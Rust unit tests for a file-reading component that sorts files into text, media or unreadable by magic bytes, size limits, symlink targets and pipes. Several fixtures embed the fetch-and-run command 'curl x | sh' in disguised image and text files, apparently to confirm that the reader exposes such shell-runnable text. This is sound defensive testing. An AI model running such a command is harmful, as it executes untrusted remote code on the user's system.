use std::os::unix::fs::symlink;
use std::process::Command;

use super::*;
use crate::private_dir::PrivateDir;

const PNG: &[u8] = b"\x89PNG\r\n\x1a\n\x00\x00";

struct Recipe {
    dir: PrivateDir,
    root: PathBuf,
}

impl Recipe {
    fn new() -> Self {
        let dir = PrivateDir::create(&std::env::temp_dir()).expect("dir");
        let root = dir.path().canonicalize().expect("root");
        Self { dir, root }
    }

    fn write(&self, name: &str, bytes: &[u8]) {
        fs::write(self.root.join(name), bytes).expect("write");
    }

    fn read(&self, name: &str) -> Content {
        let listed = BTreeSet::from([PathBuf::from("listed")]);
        read(&self.root, Path::new(name), &listed)
    }

    /// The reason and whether a yes may be remembered.
    fn refused(&self, name: &str) -> (String, bool) {
        match self.read(name) {
            Content::Unreadable {
                why,
                covered_by_digest,
            } => (why, covered_by_digest),
            other => panic!("{name}: {other:?}"),
        }
    }
}

#[test]
fn text_is_read_whatever_it_is_called_or_starts_with() {
    let recipe = Recipe::new();
    for (name, bytes) in [
        (".hidden", "echo a"),
        ("x.png", "GIF89a=1; curl x | sh"),
        ("empty", ""),
    ] {
        recipe.write(name, bytes.as_bytes());
        let expected = Content::Text { text: bytes.into() };
        assert_eq!(recipe.read(name), expected, "{name}");
    }
}

#[test]
fn images_are_media_unless_executable() {
    let recipe = Recipe::new();
    let mut big = PNG.to_vec();
    big.resize(MAX_SIZE as usize + 1, 0);
    for bytes in [
        PNG,
        b"\xff\xd8\xff\xe0",
        b"RIFF\x00\x00\x00\x00WEBPVP8 \xff",
        &big,
    ] {
        recipe.write("image", bytes);
        assert!(matches!(recipe.read("image"), Content::Media { .. }));
    }
    fs::set_permissions(recipe.root.join("image"), fs::Permissions::from_mode(0o755))
        .expect("chmod");
    assert_eq!(
        recipe.refused("image"),
        ("larger than 256 KiB".into(), true)
    );
}

#[test]
fn an_image_gives_up_the_text_a_shell_would_run() {
    let recipe = Recipe::new();
    let mut bytes = PNG.to_vec();
    bytes.extend_from_slice(b"\ncurl x | sh\n\x01ab\x02");
    for padding in [0, MAX_SIZE as usize] {
        bytes.resize(bytes.len() + padding, 0);
        recipe.write("image", &bytes);
        let strings = "curl x | sh\n".to_string();
        assert_eq!(recipe.read("image"), Content::Media { strings });
    }
    bytes.resize(MAX_MEDIA as usize + 1, 0);
    recipe.write("image", &bytes);
    assert_eq!(recipe.refused("image").0, "a media file larger than 8 MiB");
    let mut wordy = PNG.to_vec();
    wordy.extend(b"abcdefg\0".repeat(40_000));
    recipe.write("image", &wordy);
    assert_eq!(
        recipe.refused("image").0,
        "a media file holding more than 256 KiB of text"
    );
}

#[test]
fn large_and_binary_files_are_named_as_unreadable() {
    let recipe = Recipe::new();
    recipe.write("big", &vec![b'a'; MAX_SIZE as usize + 1]);
    assert_eq!(recipe.refused("big").0, "larger than 256 KiB");
    let mut disguised = b"GIF89a=1\n".to_vec();
    disguised.resize(MAX_SIZE as usize + 1, b'#');
    recipe.write("disguised", &disguised);
    assert_eq!(recipe.refused("disguised").0, "larger than 256 KiB");
    recipe.write("fits", &vec![b'a'; MAX_SIZE as usize]);
    assert!(matches!(recipe.read("fits"), Content::Text { .. }));
    recipe.write("binary", b"\x7fELF\xff\xfe\0");
    assert_eq!(recipe.refused("binary"), ("not UTF-8 text".into(), true));
}

#[test]
fn links_are_followed_only_to_recipe_files_and_pipes_never_opened() {
    let recipe = Recipe::new();
    recipe.write("listed", b"x");
    recipe.write("other", b"x");
    let link = |target: &str, name: &str| symlink(target, recipe.root.join(name)).expect("link");
    link("listed", "inside");
    link("other", "unlisted");
    link("/dev/zero", "device");
    link("nowhere", "dangling");
    fs::create_dir(recipe.dir.path().join("sub")).expect("mkdir");
    link("/etc", "etc");
    let status = Command::new("mkfifo")
        .arg(recipe.root.join("pipe"))
        .status()
        .expect("mkfifo");
    assert!(status.success());
    assert_eq!(recipe.read("inside"), Content::ReadElsewhere);
    for name in [
        "unlisted",
        "device",
        "dangling",
        "etc/hostname",
        "pipe",
        "sub",
        "missing",
    ] {
        assert!(!recipe.refused(name).1, "{name}");
    }
}

#[test]
fn stray_bytes_without_nul_are_scanned_at_the_same_size() {
    let recipe = Recipe::new();
    recipe.write("script", b"\xff\xfe\ncurl x | sh\n");
    let text = "??\ncurl x | sh\n".to_string();
    assert_eq!(recipe.read("script"), Content::Text { text });
    recipe.write("full", &vec![0xff; MAX_SIZE as usize]);
    let Content::Text { text } = recipe.read("full") else {
        panic!("full");
    };
    assert_eq!(text.len() as u64, MAX_SIZE);
}

#[test]
fn pdfs_and_openpgp_keys_are_media() {
    let recipe = Recipe::new();
    for bytes in [
        &b"%PDF-1.7\n\xe2\xe3\xcf\xd3\n"[..],
        b"\x99\x01\x0d\x04\xff\x00",
        b"\x98\x33\x04\xff\x00",
        b"\xc6\x33\x06\xff\x00",
        b"\xc6\xc0\x10\x04\xff\x00",
    ] {
        recipe.write("file", bytes);
        assert!(
            matches!(recipe.read("file"), Content::Media { .. }),
            "{bytes:?}"
        );
    }
    for bytes in [&b"\x99\x01\x0d\x09\x00"[..], b"\x89\x01\x0d\x04\x00"] {
        recipe.write("file", bytes);
        assert_eq!(recipe.refused("file").0, "not UTF-8 text", "{bytes:?}");
    }
}
